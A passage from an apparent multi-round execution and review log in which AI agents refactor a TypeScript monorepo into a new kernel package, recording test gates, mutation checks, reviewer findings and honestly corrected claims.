- **F1 (fixed).** `web-runtime.test.ts`: `importsOf` now uses `Bun.Transpiler#scanImports` (multi-line safe); a new assertion makes the scanned file set EQUAL the `Bun.build` metafile's `.ts` inputs (both directions), so the guard cannot silently skip a file the bundler pulls in. Mutations, each reverted, now red: `Buffer.from` in `server-facts.ts` (the reviewer's) → the Buffer/process test; `globalThis.process` in `sampling-fields.ts` → same; a multi-line `import {…} from "node:fs"` in `server-facts.ts` → the specifier test.
- **F2 (fixed).** The identifier scan strips `globalThis.` first (so `globalThis.process` is seen) and also flags `Bun.<member>`. Core's own `Bun` mentions are only comments and a type annotation (`workflow-spec.ts`), not matched.
- **F3 (fixed).** `frameTools` is now also a trailing parameter of `resolveImages` and `buildImageOptions` (`images.ts`), default unchanged. The providers' constructors do not pass it yet — that plumbing is S1 (kernel default `[]` + bound wrappers).
- **Gate:** `bun run check` green — typecheck + lint clean + 30599 pass, 0 fail, 29 skip.

## Review — S0 round 2

*— claude-opus-5-5, 2026-12-26 (same reviewer context as round 1; executor claude-sonnet-5-5)*

**VERDICT: APPROVE** — F1 and F2 closed and proven by mutation; F3 closed with one nit left.

**Re-run mutations** (each reverted, tree clean):
- F1: `Buffer.from` in `server-facts.ts` → red (identifier test); multi-line `node:fs` import in `sampling-fields.ts` (unwalked before) → red (specifier test); multi-line `node:crypto` in `images.ts` → red (specifier + bundle); walk not following `@tentacle/*` → red (coverage + new scanned == bundled assertion).
- F2: `globalThis.process` in `sse.ts` → red; `Bun.env` in `retry.ts` → red.
- F3: plumbing present in `resolveImages`/`buildImageOptions` (`images.ts:398`, `:440`), defaults unchanged.
- The test also passes when run from `packages/providers` (the `process.cwd()` resolve does not depend on the repo root).

**Nit (non-blocking, for S1):** no test pins the new `frameTools` pass-through: dropping it from the `resolveImages` → `selectRequestImages` call leaves all 9 tests green. S1's bound wrappers should pin it.

**Gate** (`bun run check`, rerun): typecheck + lint clean, **30599 pass, 29 skip, 0 fail** (30628 tests, 2153 files) — identical to round 1, nothing new broken.

## Execution — S1

*— claude-opus-5-5, 2026-12-26*

**Baseline at start:** agent tests 111 files / 1369 `test(` (unchanged at the end);
`git diff --stat main -- packages/{agent,providers,core,daemon,cli}/test` is EMPTY
(no existing test touched — not even an addition there; the new tests are in
`packages/kernel/test`).

**Red first**
- `kernel/test/web-runtime.test.ts` against a pre-move `kernel/src/index.ts`
  (`export * from "@tentacle/providers/web"`): 3 of 4 red — walk reaches no
  provider, `/index.ts → @tentacle/providers/web`, `Bun.build` cannot resolve it.
- `kernel/test/tool.test.ts` against a stub `tool.ts`/`zod.ts` (every function
  throws `not implemented`): 0 pass (5 fail + the Zod describe errors).
- `kernel/test/journey.test.ts` against the `runAgent` stub (`src/run.ts`):
  4 of 4 red on the ASSERTIONS (`Expected to contain "UE5HLW…"`, `Received: ""`;
  `Expected "cancelled"`, `Received: undefined`), not on an import. Kept red
  through `test.failing` (drift 4).

**As built** (dependency order)
- New `packages/kernel` (`package.json`: `private`, exports `.`, `./zod`, and one
  explicit `./internal/<file>` per shim target; Zod + `zod-to-json-schema` are
  OPTIONAL peers, dev-only here).
  - `src/model.ts` — the contract, ONE definition: `Role`, `JsonSchema`,
    `ToolDefinition`, `ToolCall`, `ImageRef`, `KernelMessage` (7 fields),
    `ReasoningRecord`/`Body`/`AnthropicReasoningBlock`, `Usage`, `tokenCount`,
    `ModelStopReason`, `StreamEvent`, `ReasoningEffort`, `ChatRequest` (base,
    no `priority`/`onSlot`), `AttachmentSource`, `ModelProvider<R = ChatRequest>`
    (generic over the request).
  - `git mv` (history kept): `providers/src/{sse,tool-call-stream,retry,images,
    json-schema-2020,sampling-fields,server-facts,base64,anthropic-cache}.ts` →
    `kernel/src/providers/`, `openai-provider.ts` → `providers/openai.ts`,
    `anthropic-provider.ts` → `providers/anthropic.ts`; `core/src/{dsml,
    tool-call-leak}.ts` → `kernel/src/`. Only their imports changed (core →
    `../model.ts` & co., `ChatMessage`/`AttachmentRef` → `KernelMessage`/`ImageRef`),
    plus `frameTools`: kernel default `NO_FRAME_TOOLS = []`
    (`providers/images.ts:35`), a `frameTools?` config field on both providers
    passed to `buildImageOptions` (`providers/openai.ts:138`, `:463`;
    `providers/anthropic.ts:128`, `:220`).
  - Moved out of larger core files into `src/wire-arguments.ts`
    (`classifyArguments`, `invalidArgumentsMarker`, `wireArguments`) and
    `src/image-labels.ts` (`formatBytes`, `attachmentLabel`, `imageOverCapReason`,
    + mirrored `MAX_IMAGE_BYTES`/`IMAGE_MIME_TYPES`/`isKnownImageType`, pinned equal
    to the protocol's).
  - `src/tool.ts` (`KernelTool`, `toolDefinition`, `parseToolInput`, `runTool`:
    JSON Schema verbatim, top-level `required` check or the tool's `validate`,
    every failure an error result — `ToolRegistry.execute`'s messages);
    `src/zod.ts` (`zodTool`, schema via `zodToJsonSchema(…, {target:"openApi3"})`
    as the registry does); `src/run.ts` (`runAgent` contract types + stub that
    rejects); `src/index.ts`.
- `packages/core/src/model.ts` imports AND re-exports the kernel types
  (`:9-39`); `ChatMessage extends KernelMessage` (`:41`); `ChatRequest extends`
  the kernel's with `messages: ChatMessage[]`, `priority`, `onSlot` (`:239`);
  `ModelProvider = KernelModelProvider<ChatRequest>` (`:268`). `history-validity.ts`,
  `attachments.ts`, `image-file.ts` re-export the moved functions;
  `core/package.json` dep. `core/src/index.ts` unchanged (its `export *` lines
  reach the re-exports).
- Shims at every moved old path: `export * from "@tentacle/kernel/internal/<file>"`
  (`providers/src/{sse,tool-call-stream,retry,json-schema-2020,sampling-fields,
  server-facts,base64,anthropic-cache}.ts`, `core/src/{dsml,tool-call-leak}.ts`).
  Round-2 nit 2: the three image-facing shims are BOUND — `providers/src/images.ts`
  re-exports the kernel module and overrides `selectToolImageIds`,
  `selectToolImages`, `selectRequestImages`, `buildImageOptions`, `resolveImages`
  with `frameTools = DESKTOP_FRAME_TOOL_NAMES`; `openai-provider.ts` /
  `anthropic-provider.ts` export a subclass of the kernel provider with
  `frameTools: config.frameTools ?? DESKTOP_FRAME_TOOL_NAMES`. So
  `providers/src/index.ts` and `web.ts` are unchanged and expose ONE variant each.
- `tsconfig.json` `paths` (`@tentacle/kernel`, `/zod`, `/internal/*`),
  `providers/package.json` dep, `bun.lock`, AGENTS.md §6 16 → 17 packages.
- Round-2 nit 1 (an S2a plan fix): the S2a `betweenRounds` mutation now awaits a
  `setTimeout(0)` macrotask; the type is named as the primary guard. Nit 3:
  the `./internal/<file>` exports exist; `core/src/model.ts` re-exports the types.

**New tests** (`packages/kernel/test`, 27): `web-runtime` (4: walk from the
kernel entry — every specifier relative and inside `kernel/src`, so no
`@tentacle/*`, `node:`, `bun:` or Zod; no `Buffer`/`process`/`Bun.`; browser
bundle with no `node_modules` input and bundled == scanned); `contract` (5:
type identities incl. `keyof ImageRef == keyof AttachmentRef`, kernel ⇄ core
`ModelProvider`; core/providers names `toBe` the kernel's; bound wrappers are
NOT the kernel's and the providers are subclasses; mirrored constants; a grep
guard that the moved functions are defined nowhere else); `frame-tools` (7, the
S0 review nit); `tool` (7); `journey` (4, `test.failing`).

**Non-vacuity by mutation** (each reverted): `resolveImages` drops `frameTools`
→ frame-tools 2 red; `buildImageOptions` drops it → 6 red; OpenAI / Anthropic
ignore `config.frameTools` → 2 red each; OpenAI shim unbound → 1 red; images
shim `resolveImages` default `[]` → 1 red; core redefines `tokenCount` →
contract 2 red; a runtime `@tentacle/core` import in `providers/sse.ts` →
web-runtime 2 red; `import { z } from "zod"` in `tool.ts` → 1 red; `typeof Buffer`
in `base64.ts` → 1 red; an extra optional `ImageRef` field → `tsc` error
(`contract.test.ts:25`; before adding the `keyof` check it was GREEN — the
two-way assignability alone missed it).

**Drift from Implementation (and why)**
1. **`image-sniff.ts` / `jpeg-decode.ts` NOT moved.** The providers need only
   `imageOverCapReason` + `formatBytes` + `attachmentLabel`; `jpeg-decode` pulls
   `png-decode`. Moving the three functions (and not the files) keeps the kernel
   smaller and the 2 `core/test` deep imports untouched — no shim needed.
2. **`MAX_IMAGE_BYTES` / `IMAGE_MIME_TYPES` / `isKnownImageType` are mirrored,
   not moved.** They are the protocol's (the wire truth, the schema enforces
   them); the kernel must not import `@tentacle/protocol`. Same pattern as the
   plan's `maxRounds` default: a test pins them equal (`contract.test.ts`).
3. **`./internal/<file>` exports are explicit keys, not `./internal/*`.** The
   wildcard broke `apps/mobile/test/bundle-node-free.test.ts` (its resolver
   matches exact `exports` keys: `@tentacle/kernel/internal/dsml is not exported`).
4. **The journey cases are `test.failing`**, not plain red tests: plain red
   would make `bun run check` red at this slice's merge. `test.failing` passes
   while the assertion fails and FAILS once it passes, so S2a must flip them to
   `test` (header comment says so). Cast needed: bun-types lacks `failing`.
5. **`base64.ts` also got a shim** (S0 created it after the plan's list; its S0
   test deep-imports it). **`classifyArguments`** (used by core's history repair)
   moved with `wireArguments` and is exported from the kernel index.
6. **The kernel index exports everything** moved (private until S3); the public
   façade / internal split is S3's.
7. `desktop_shot` still appears in the kernel's frame-omitted placeholder text
   (`providers/images.ts`, unchanged): unreachable with the kernel's `[]` default;
   left verbatim (no behaviour change in S1).

**Gate:** `bun run check` green — typecheck + lint clean (0/0, 4043 files) +
**30626 pass, 29 skip (opt-in), 0 fail** (30655 tests, 2158 files) = S0's 30599 + the
27 new kernel tests. One earlier full run had 1 fail in
`packages/exec/test/confinement.test.ts` F2 (`EBADF … kqueue` inside
`Bun.spawnSync(["mkfifo"])`, under parallel load): unrelated to this slice
(exec untouched), green 3/3 alone and in the next full run — recorded, not hidden.

**Commits:** the `git mv`s are their own commit (old paths deleted, new paths
added — git records them as renames; that commit alone does not build), then the
shims and everything else.

**Unverified:** no harness bench run for S1 (the plan's S1 bench is the
orchestrator's; not blocking: no `providers/test` request golden changed — the
test diff vs `main` is empty). The kernel has not run in a real browser or edge
runtime (bundled + statically checked only).

## Review — S1

*— claude-opus-5-5, 2026-12-26 (fresh context; SAME model as the executor — shared blind spots possible; a load-bearing slice would ideally get a different model)*

**VERDICT: REQUEST-CHANGES** (two small, cheap fixes; the rest holds).

**Findings**
1. **Graph guard misses type-only imports** (`packages/kernel/test/web-runtime.test.ts:26`, `Bun.Transpiler#scanImports` drops `import type`). Mutation: appended `import type { AttachmentRef } from "@tentacle/protocol"` to `kernel/src/model.ts` → **27/27 kernel tests green**, and `tsc` resolves it through the monorepo `paths`. So the kernel can silently grow a type dependency on `@tentacle/*` (its `.d.ts` would not stand alone at S3). Fix: also scan raw `import`/`export … from "…"` and `import("…")` specifiers (type-only included), or typecheck the kernel with no `@tentacle/*` paths.
2. **Desktop semantics still in the kernel** (owner scope: desktop OUT). `kernel/src/providers/images.ts:53` `MAX_DESKTOP_FRAMES`, `desktopKeep`/`desktopOmitted` (`:193-249`, `:139`), and the placeholder at `:644` «take a new `desktop_shot` if you need one». Unreachable with the `[]` default, but `frameTools` is now a kernel provider config field (`providers/openai.ts:139`, `anthropic.ts:128`): a kernel user who sets it gets a model told to call a tool that does not exist for them. Drift 7 records it, but C11's aim was the desktop NAME out of the provider core. Fix: generic naming (frame) + the omitted-frame note injectable (kernel default generic text), tentacle's bound shims pass today's text verbatim — byte-identical for tentacle (pinned by `desktop-frame-budget.test.ts` + `frame-tools.test.ts`).

**Gate (re-run):** `bun run check` exit 0 — typecheck + lint clean; **30626 pass, 29 skip (opt-in), 0 fail, 30655 tests / 2158 files** (= Execution).

**Mutations (mine, all reverted, tree clean):** Anthropic shim unbound → `frame-tools` 1 red; images shim `selectToolImages` default `NO_FRAME_TOOLS` → `desktop-frame-budget.test.ts` + `frame-tools` 2 red; kernel OpenAI drops `config.frameTools` → 2 red; `checkRequired` always ok → `tool.test.ts` 1 red; type-only `@tentacle/protocol` import → 0 red (finding 1).

**Premises:** moves = imports re-pointed + `frameTools` plumbing only (diffed each moved file vs `main`: `sse`, `anthropic-cache`, `json-schema-2020`, `sampling-fields`, `server-facts`, `base64`, `dsml`, `tool-call-leak` byte-identical) TRUE; `images.ts:35`, `anthropic.ts:128/:220`, `core/model.ts:41/:239/:268` TRUE; `openai.ts:138/:463` off by one (`:139/:464`), harmless; `desktop-frame-budget.test.ts:50` via `index.ts` TRUE (my mutation reddens it); existing tests untouched (`git diff main -- packages/{agent,providers,core,daemon,cli}/test` empty) TRUE.

**Attacks tried:** (a) retry/local-gate lose `priority`/`onSlot` through the kernel-typed `RetryingModelProvider` — no, the request object is forwarded as is (`retry.ts:199`) — holds; (b) an unbound provider constructed somewhere — only `select-provider.ts:111`, importing the bound shims — holds; (c) error-class identity across shims (`ModelRequestError` instanceof) — one class re-exported — holds; (d) a second loop/fork — `kernel/src/run.ts` is a rejecting stub, no round loop in the kernel — holds; (e) end-to-end trace: the kernel entry `Bun.build` for browser, loaded with `Buffer`/`process` deleted, OpenAI provider with an injected `fetch` and one image ref → `text,done`, the base64 image in the body — holds; (f) type-only out-of-scope import — finding 1.

**Holds:** plan match (drifts 1–7 justified; journey `test.failing` is a sound way to keep it red without a red gate); one definition of the contract (core re-exports); shims correct and bound; no `node:`/`Buffer`/runtime Zod in the entry; tool schemas unchanged for tentacle (registry untouched; `zodTool` uses the same `openApi3` target).

**Executor:** honest and precise Execution (counts, flake, unverified parts all match); mutations claimed reproduce.

## Execution — S1 round 2

*— claude-opus-5-5, 2026-12-26 — answers «## Review — S1»*

- **Finding 1 (fixed).** `kernel/test/web-runtime.test.ts`: a new test scans
  EVERY `kernel/src` file's raw specifiers (comments stripped) — `from "…"`,
  `import "…"`, `import("…")`, so `import type` / `export type … from` /
  `typeof import()` too — and requires each to be relative and inside
  `kernel/src` (only `zod.ts` may name `zod`, `zod-to-json-schema`). Red
  first: the reviewer's mutation (`import type { AttachmentRef } from
  "@tentacle/protocol"` in `model.ts`) → 1 red (`/model.ts → @tentacle/protocol`),
  where the old guard stayed green; also red: `export type { NOTE_KIND } from
  "@tentacle/core"` and `type _C = typeof import("@tentacle/core")`.
- **Finding 2 (fixed).** No desktop semantics in the kernel:
  `kernel/src/providers/images.ts` — `MAX_DESKTOP_FRAMES` → `MAX_FRAMES`,
  `desktopKeep` → `frameKeep`, `desktopOmitted` → `framesOmitted`, the
  placeholder is `ImageBuildOptions.frameNote ?? defaultFrameNote` (generic:
  «only the newest 2 frames of this tool are sent — call it again for a fresh
  one»), `buildImageOptions` takes a trailing `frameNote`; both providers take
  `frameNote?` in their config and pass it (`openai.ts`, `anthropic.ts`). The
  kernel's strings name no desktop tool (grep guard in `frame-tools.test.ts`).
  Tentacle keeps today's words and names, byte for byte, in the bound shims:
  `providers/src/images.ts` exports `desktopFrameNote` (the old text),
  `MAX_DESKTOP_FRAMES` (an alias of `MAX_FRAMES`), and `selectToolImages` /
  `selectRequestImages` / `buildImageOptions` / `toolResultImages` that bind the
  note and expose / accept the old `desktopOmitted` field; the
  `openai-provider.ts` / `anthropic-provider.ts` subclasses bind
  `frameNote: config.frameNote ?? desktopFrameNote`. Existing tests unchanged
  (`git diff --stat main -- packages/{agent,providers,core,daemon,cli}/test`
  empty); `desktop-frame-budget.test.ts` passes untouched.
  Red first (`frame-tools.test.ts`, 8 new cases): 6 red on the assertions before
  the change (kernel note generic ×2, custom `frameNote` ×2, `toolResultImages`
  default, grep guard); the 2 "tentacle keeps the desktop note verbatim" cases
  are green on both by design — they pin byte-identity.
- **Mutations** (each reverted): kernel default note back to the desktop text →
  4 red; the tentacle note one character off → 3 red; OpenAI subclass drops
  `frameNote` → 1 red; Anthropic ignores `config.frameNote` → 2 red; shim
  `toolResultImages` unbound → 1 red; shim `selectRequestImages` alias emptied →
  `desktop-frame-budget.test.ts` 1 red; shim `toolResultImages` ignoring the
  legacy `desktopOmitted` → `desktop-frame-budget.test.ts` 1 red.
- **Left (debt, not in the finding):** the kernel's generic tool-image
  placeholder still says «call image_view again to see it» (`images.ts`,
  `toolResultImages`) — a tentacle tool name, unchanged from `main`; the same
  injectable-note treatment fits it, at S3 when the façade's messages are fixed.
  The design-doc citations (`docs/feat/desktop-act-observe.md`) stay in comments.
- **Gate:** `bun run check` exit 0 — typecheck + lint clean (0/0, 4043 files) +
  **30635 pass, 29 skip (opt-in), 0 fail** (30664 tests, 2158 files) = round 1's
  30626 + 9 new kernel tests (1 web-runtime, 8 frame-tools).

## Review — S1 round 2

*— claude-opus-5-5, 2026-12-26 (fresh context; SAME model as the executor)*

**VERDICT: APPROVE**

**Findings of «## Review — S1»**
1. **Closed.** The raw-specifier scan (`kernel/test/web-runtime.test.ts`) now reddens my round-1 mutation (`import type … from "@tentacle/protocol"` in `model.ts` → 1 red) and a new one (`typeof import("@tentacle/core")` in `providers/openai.ts` → 1 red).
2. **Closed.** `grep -i 'desktop|browser'` over `kernel/src` code: only the Web-Crypto doc comment and the `desktop-act-observe.md` citations in comments. `MAX_FRAMES` / `frameKeep` / `framesOmitted` / an injectable `frameNote` with a generic default. The tentacle note in `providers/src/images.ts` (`desktopFrameNote`) is byte-identical to `main`'s text (`MAX_FRAMES` = 2 = the old `MAX_DESKTOP_FRAMES`). The legacy `desktopOmitted` / `MAX_DESKTOP_FRAMES` names survive only in the bound shims.

**Mutations (mine, all reverted, tree clean):** kernel default note back to the desktop text → 4 red; the tentacle note off by one word → 3 red; Anthropic shim drops `frameNote` → 1 red; Anthropic shim unbinds `frameTools` → 2 red; round-1 set re-run: images shim `selectToolImages` default `NO_FRAME_TOOLS` → `desktop-frame-budget.test.ts` + 1 red; kernel OpenAI drops `config.frameTools` → 4 red; `checkRequired` always ok → 1 red.

**Gate (re-run):** `bun run check` exit 0 — **30635 pass, 29 skip (opt-in), 0 fail, 30664 tests / 2158 files** (= Execution round 2). Existing tests still untouched.

**Attacks tried:** the shim's `toolResultImages` spread order (`{frameNote, ...options}`) could let an explicit `frameNote: undefined` fall back to the generic note — the kernel's `buildImageOptions` adds the key only when defined, and the providers call the kernel's own function with the config-bound note, so tentacle never reaches it (holds); something outside the shims reading `desktopOmitted` — none outside `providers/src/images.ts` (holds); an unbound provider — still only `select-provider.ts:111` via the shims (holds).

**Carried debt (nit, not blocking; private until S3):** `kernel/src/providers/images.ts:660` still says «call image_view again» — a tentacle tool name, unchanged from `main`. It is not desktop/browser, but a devkit user has no `image_view`. Give it the same injectable-note treatment before S3's public façade.

**Executor:** fixed both findings exactly, red-first claims reproduce, and it declared the `image_view` leftover itself.

## Execution — S2a

*— claude-opus-5-5, 2026-12-26*

**Baseline at start:** agent tests 111 files / 1369 `test(` (pre-existing files
unchanged at the end: still 1369). Acceptance 1, measured against the merge-base
`209ceb2c8` (`main` has since moved on: `git diff main` also shows main's own
`core/test/sensors/outbox.test.ts` change, not this branch's):
`git diff --diff-filter=MDR 209ceb2c8 -- packages/{agent,providers,core,daemon,cli}/test`
is EMPTY; added: `agent/test/loop-golden.test.ts` + 36 `agent/test/fixtures/loop-golden/*.json`.

**Step 1 — goldens on the UNCHANGED loop** (own commits `97557603f`, `8604b7492`).
`agent/test/loop-golden.test.ts`: per scenario ONE ordered timeline — every
`AgentEvent`, every request handed to `model.stream` (`signal` → marker), and the
side effects interleaved: `hooks.notifyModelRequest` / `turnEnd` / `turnEndNotify` /
`turnStart` / `forgetModelRequestBaseline` (a `RecordingHooks extends HookRunner`),
`trace` spans, `onTurnFinished`, `agentJobs.userMessage` (`RecordingJobs extends
AgentJobs`), permission asks, tool runs — plus the final history. Counter clock
(`now`), fixed server windows; `undefined`/functions kept as markers, so key presence
counts; compared as canonical JSON (`JSON.stringify(JSON.parse(file))`). 36 scenarios:
plain answer, one tool round, parallel tools (read-only), `agent_task` lane group,
permission deny/allow, cancel before round / mid-stream / after stream / during a
tool, leak re-ask, double leak, truncation re-ask (+ spent re-ask), empty-length
re-ask, empty nudge ×2 → `empty_turn`, stream cut, cut tool call, `max_iterations`
final (steer before and during the report), final round failing, `max_token_budget`
(tool round, and prose), the context ladder (5 turns: the room-left instructions =
the pre-flight `contextReset` gate, then compaction + retry), ladder fail
(`autoCompact` off), `length` at a full window, server-refused context,
`context_reset`, steering mid + late, child note mid-turn, `turn_end` hook continue,
`turn_start` note, `turn_start` stop (+ a steer drained), resume from a suspended
call, provider error after text, voice `reasoning: "off"`, `privacy_notice`,
server window < configured. Green 3/3 on the old loop; plus one perturbation test
(swap `history_commit` / `tool_start` in a recorded trace → no match).

**Then the refactor** (as built)
- `kernel/src/loop.ts` — `runLoop<M, E, R, X, T>` (`:244`): the loop of
  `agent.ts:2175-2851` moved verbatim in order, tentacle concerns as hooks
  (`LoopHooks` `:130`). Kernel-owned: cancellation at every boundary, leak /
  `length` re-asks, empty nudge, cut-tool-call / no-stop-reason errors, the no-tools
  final round, the token budget (own counter when no `spent`). Constants moved with
  it (`DEFAULT_MAX_ROUNDS` `:37`, `MAX_*`, `CONTINUE_NUDGE`, `TRUNCATION_REASK_NOTE`,
  the two final nudges); `agent.ts` imports `TRUNCATION_REASK_NOTE` (its compaction
  path uses it) instead of a second copy. Steering window: late `drain()` `:543`,
  final drain `:694`, both hooks synchronous by type.
- `kernel/src/stream-cut.ts` — `ModelStreamCutError` + `CutToolCallInfo` moved from
  `core/src/truncation.ts`, which re-exports them (`:84`, one definition).
- `agent/src/agent.ts` — `runTurn` keeps its prelude, then
  `yield* runLoop<ChatMessage, AgentEvent, ChatRequest, LadderOutcome, RoundOutcome>`
  (`:2186`) with hooks over the existing private methods (`serverWindow`,
  `flushMidTurn`, `projectedTools`, `maybePrune`, `noteContextUsage`,
  `requestHistory`, `planRequest`, `recoverContext`, `notifyModelRequest`,
  `notifyTurnEnd`, `anchorContext`, `addSpend`, `runToolCalls`); per-round state
  (`server`, `caps`, `tools`, `history`, `budget`, `thinking`) in the closure.
  `runToolCalls` stays tentacle's (S2b). Public API unchanged; `AgentEvent`
  unchanged (kernel events are a subset, `tsc` checks the `yield*`). No wire change.
- `kernel/src/executor-min.ts` (temporary sequential executor, deleted in S2b),
  `kernel/src/inline-images.ts` (bytes → sha-256 `ImageRef` + in-memory source),
  `kernel/src/run.ts` (`runAgent` `:71` over `runLoop`; events text / reasoning /
  tool_* / turn_end; errors thrown, never a stop reason). `agent/package.json` dep.
- Single broker untouched: no change in `permission-gate.ts`, `cli/`, or the gate
  construction (`git diff 209ceb2c8 --stat -- packages/agent/src packages/cli` =
  `agent.ts` only, the round loop region and imports).

**Tests:** goldens 37/37 byte-identical; `kernel/test/loop.test.ts` (14: plain loop
with no hooks, tool round, each stop reason incl. mid-stream cancel, empty nudge,
leak, stream cut; the steering window — a `setTimeout(0)` queued inside the last
`drain` / `betweenRounds` fires after `turn_end` is seen, end_turn and final-report
paths; `DEFAULT_MAX_ROUNDS === DEFAULT_MAX_ITERATIONS`; core's `ModelStreamCutError`
`toBe` the kernel's). Journey: the 4 `test.failing` cases are now `test` and GREEN
(both APIs: image base64 in request 1, parsed args, result in request 2, event
sequence, `end_turn`; cancel → `cancelled`, no assistant message).

**Non-vacuity by mutation** (each reverted, `loop.ts`/`agent.ts` diffed back):
M1 `history_commit` moved after the tool round → 12+ goldens red + kernel tool-round
test red; M2 `await setTimeout(0)` after the late `drain()` → `integration.test.ts`
"no macrotask fits … (end_turn)" + "a slow turn_end hook …" + kernel window test red;
M3 the same after `betweenRounds()` → those two daemon tests + 2 kernel window tests
red; M2′ a macrotask before the final-report drain → daemon "(max_iterations)" +
kernel final-window test red; M2b `await Promise.resolve()` (a microtask) → all green,
as plan review F1 predicted; type guard: tentacle's `betweenRounds` made `async` →
`tsc` TS2322.

**Drift from Implementation (and why)**
1. **Await parity.** The first cut wrapped `serverWindow()` / `planRequest()` /
   `turnEnd()` in `async` hooks: goldens stayed identical, but
   `daemon/test/integration.test.ts:888` ("prompt acks before the model runs",
   `model.calls` length 1 at the ack) went red — it observes how many microtasks
   precede `model.stream`. So every awaited hook is awaited ONCE on the promise the
   caller returns (`roundContext` → `this.serverWindow()`, `planRequest` →
   `this.planRequest(…)`, `onWouldEnd` → `hooks.turnEnd(…)`) and its sync follow-up is
   a separate hook (`sizeRequest`, `wouldEndContinue`, `onRetry`, `resetsBudget`);
   `runTools` / `onContextFull` return tentacle's own generators (no wrapper layer).
   Hence the extra hooks and the `X`/`T` type params beyond the plan's list.
   `roundContext` also runs before the final round's plan (the old
   `await this.serverWindow()` there).
2. ~~**Golden `agent-task-lane` re-recorded on the OLD loop** (`8604b7492`).~~
   **Corrected in round 2: false on the final code** — the flip was seen on the
   intermediate async-wrapper cut, and the claim was not re-checked after the await
   parity fix; the original fixture passes 3/3 on HEAD and is restored. Original
   text: with two ungated children the trace recorded a microtask race (child two's
   `subagent_end` vs the parent's `tool_result` of child one); one more generator
   layer (`runLoop`) flips it. Not a semantic change (results still yielded in call
   order, `runGroup` untouched), but a golden must pin semantics: child two now
   answers only after the parent yielded child one's result. Re-recorded with
   `agent.ts` restored to HEAD, green 3/3, then the refactor reapplied — all 37 green.
3. The plan's `requestExtras` is folded into `projectHistory().build()` (it returns
   `reasoning` with the messages: one `markVoice` call, as before); `onRequest` and
   `observeRound` are separate (the `ThinkingClock` ctor reads no clock, so order is
   kept); `beforeFinalRound` added for the final round's `markVoice` (outside the try,
   as before).
4. `runAgent` forwards only text / reasoning / tool_* / turn_end; `max_token_budget`
   maps to `max_rounds` but is unreachable (no budget option). `result` settles when
   the iteration ends. S3 decides the public shape.

**Gate:** `bun run check` exit 0 — typecheck + lint clean (0/0, 4085 files) +
**30686 pass, 29 skip (opt-in), 0 fail** (30715 tests, 2160 files).

**Unverified:** the harness bench vs `main` (orchestrator, plan §Behaviour 3 — gates
this slice's merge). Microtask-level timing beyond what the tests observe: every
await is at parity, but each event yielded by the loop now passes one more generator
layer (`runLoop`), so cross-task microtask interleavings can in principle differ
(none observed on the final code: drift 2 corrected in round 2); macrotask order is
unchanged.

## Review — S2a

*— claude-opus-5-5 (fresh context; SAME model as planner and executor — shared blind spots survive; a different-family pass on the loop is still advisable), 2026-12-26*

**VERDICT: APPROVE** (findings 1–2 are doc/test fixes to land before merge; 3–5 are S2b/S3 debt; the harness bench stays the orchestrator's merge gate).

**Gate.** typecheck + lint clean (4085 files). `bun run test`: run 1 **30685 pass / 29 skip / 1 fail** (`cli/test/decision-guard-worker-journey.test.tsx` J1, last guard verdict missing from the log; 5/5 alone and 36/36 in 12-way parallel load — not reproduced); run 2 19 fails in providers/daemon files (load, avg 15 from other sessions); run 3 **30686 pass / 29 skip / 0 fail**. Same flake class as `docs/fix/guard-unavailable-notice.md:264`.

**Findings**
1. **Execution drift 2 is false on HEAD.** The ORIGINAL `agent-task-lane` golden + test (`97557603f`) pass **3/3 on HEAD**: the final loop does not flip child two's `subagent_end` vs the parent's `t1` `tool_result` (the flip came from the earlier async-wrapper cut). So no user-visible ordering change hides behind the re-record (good), and the re-record was legitimate (verified: all 37 goldens green with `agent.ts` swapped back to `209ceb2c8`), but it was unnecessary and weakened the pin. Fix: correct the Execution text; optionally restore the original fixture.
2. **Golden gaps (caught elsewhere).** Surviving mutants vs goldens + kernel tests: leak re-ask without `budgetFrom++` (`loop.ts` leak branch) and the final report dropping its `reasoning`. Both caught by existing agent tests (`a DSML-leaked tool call …` ×2, `reasoning echo … forced final report`), so behaviour is pinned; the goldens are not complete for cap-adjacent paths. Note only.
3. **Hook shape fitted to a microtask count.** `sizeRequest`/`wouldEndContinue`/`onRetry`/`resetsBudget` exist only so `daemon/test/integration.test.ts:888` (in-memory, `queueMicrotask` channel) keeps its microtask count before `model.stream`. Parity is real for the awaited hooks; the real guarantee (macrotask) does not need it. S3 must not freeze these as the public hook surface without that reason written next to them.
4. **`runAgent` `result` never settles** if the consumer `break`s early or never iterates (`run.ts:71-112`, no `finally` settle). Internal until S3; S3 decides.
5. Plan wording: «`session_start` hook note» is `turn_start` (`agent.ts` has no `session_start`); golden `turn-start-hook-note` covers it.

**Mutations (each reverted, `loop.ts` byte-identical via `cmp`).** No `history_commit` → 15 red; no post-stream abort check → `cancel-after-stream` red; no `onStop` → 4 red; no final drain → golden `max-iterations-final` + 2 agent/daemon tests red; `setTimeout(0)` after late `drain()` → daemon "no macrotask fits … (end_turn)", "a slow turn_end hook …" + kernel window red; same after `betweenRounds()` → those + kernel `betweenRounds` window red; `await Promise.resolve()` there → green (as designed).

**Attacks tried / what holds.** Steering window: no await between late drain and `turn_end` (`loop.ts` would-end path, final drain); microtask gaps safe because enqueue arrives on a macrotask even over the production `createChannelPair` (`in-process-runtime.ts:53`). Single broker: `git diff 209ceb2c8 -- packages/{cli,daemon,client,transport,protocol,tui}` empty; `agent.ts` permission/`beforeRun` wiring only re-indented. Commit order: `history_commit` after the assistant push, before `runTools`, as before. Cancel/error: every old `signal.aborted` site present; stream errors, cut, ladder `fail` rethrown unchanged; final-round failures swallowed as before. Old/new line-by-line (round top, final round, budgets, voice, `notesFlushedMidTurn`): equivalent. ONE loop: `agent.ts` runs `runLoop`; executor-min imported only by `run.ts` and its test. Acceptance 1: `git diff --diff-filter=MDR 209ceb2c8 -- packages/{agent,providers,core,daemon,cli}/test` empty; `kernel/test/journey.test.ts` only `test.failing` → `test`, assertions unchanged. Goldens deterministic (3 runs + 3 full gates).

**Executor behaviour.** Careful, mutations honestly recorded; one claim (drift 2) asserted from an intermediate state without re-checking on the final code.

## Execution — S2a round 2

*— claude-opus-5-5, 2026-12-26 — answers «## Review — S2a»*

- **Finding 1 (fixed).** Restored the ORIGINAL `agent-task-lane` scenario and
  fixture from `97557603f` (`git checkout 97557603f -- packages/agent/test/loop-golden.test.ts
  packages/agent/test/fixtures/loop-golden/agent-task-lane.json`; `git diff 97557603f --
  packages/agent/test` now empty): 37/37 green 3/3 on HEAD. Execution drift 2 is
  corrected in place: it was asserted from the intermediate async-wrapper cut and not
  re-checked after the await-parity fix; on the final loop the ungated children keep
